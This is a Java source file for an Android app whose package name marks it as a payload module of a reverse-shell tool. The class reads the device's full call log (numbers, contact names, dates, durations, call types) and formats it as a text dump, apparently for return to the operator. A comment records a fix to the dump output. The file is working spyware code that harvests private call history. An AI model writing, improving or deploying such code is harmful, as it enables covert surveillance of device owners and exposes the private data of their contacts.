package com.example.reverseshell2.Payloads;

import android.app.Activity;
import android.content.Context;
import android.database.Cursor;
import android.net.Uri;
import android.provider.CallLog;

import java.util.Date;

public class readCallLogs {

    Context context;
    Activity activity;

    public readCallLogs(Context context, Activity activity) {
        this.context = context;
        this.activity = activity;
    }

    /**
     * Returns the call log formatted, "No call logs found on the device"
     * when empty, and null on failure. The old version started the builder
     * as null so every dump began with the string "null".
     */
    public String readLogs() {
        Uri allCalls = Uri.parse("content://call_log/calls");
        Cursor c = null;
        StringBuilder call_logs = new StringBuilder();
        try {
            c = context.getContentResolver().query(allCalls, null, null, null, null);
            if (c == null || !c.moveToFirst()) {
                return "No call logs found on the device";
            }
            for (int i = 0; i < c.getCount(); ++i) {
                String iterator = String.valueOf(i);
                String num = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.NUMBER));
                String name = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.CACHED_NAME));
                String duration = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DURATION));
                String typeStr = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.TYPE));
                String callDate = c.getString(c.getColumnIndexOrThrow(CallLog.Calls.DATE));
                int type;
                try {
                    type = Integer.parseInt(typeStr);
                } catch (NumberFormatException | NullPointerException e) {
                    type = -1;
                }
                Date callDayTime;
                try {
                    callDayTime = new Date(Long.parseLong(callDate));
                } catch (NumberFormatException | NullPointerException e) {
                    callDayTime = new Date(0);
                }
                call_logs.append("#").append(iterator).append("\n")
                        .append("Number : ").append(num).append("\n")
                        .append("Name : ").append(name).append("\n")
                        .append("Date : ").append(callDayTime).append("\n")
                        .append("Duration : ").append(duration).append("\n")
                        .append("Type : ").append(type).append("\n\n");
                if (!c.moveToNext()) {
                    break;
                }
            }
        } catch (SecurityException | NullPointerException e) {
            return "No call logs found on the device";
        } finally {
            if (c != null) {
                c.close();
            }
        }
        return call_logs.toString();
    }
}
